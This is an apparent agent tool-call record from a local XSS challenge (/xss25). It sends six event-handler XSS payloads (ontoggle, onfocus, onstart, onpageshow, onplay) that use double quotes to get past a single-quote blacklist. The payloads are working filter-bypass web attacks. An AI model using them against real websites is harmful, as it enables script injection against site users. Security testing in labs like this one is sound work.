# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用双引号绕过单引号黑名单，测试未被拦截的事件处理器触发 alert(\"XSS\")","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:33050/xss25","variables":{"p":["\u003cdetails open ontoggle=alert(\"XSS\")\u003e","\u003cinput autofocus onfocus=alert(\"XSS\")\u003e","\u003cmarquee onstart=alert(\"XSS\")\u003e","\u003cbody onpageshow=alert(\"XSS\")\u003e","\u003cselect autofocus onfocus=alert(\"XSS\")\u003e","\u003cvideo autoplay onplay=alert(\"XSS\")\u003e"]}},"identifier":"xss25_event_handler_probe"}
```

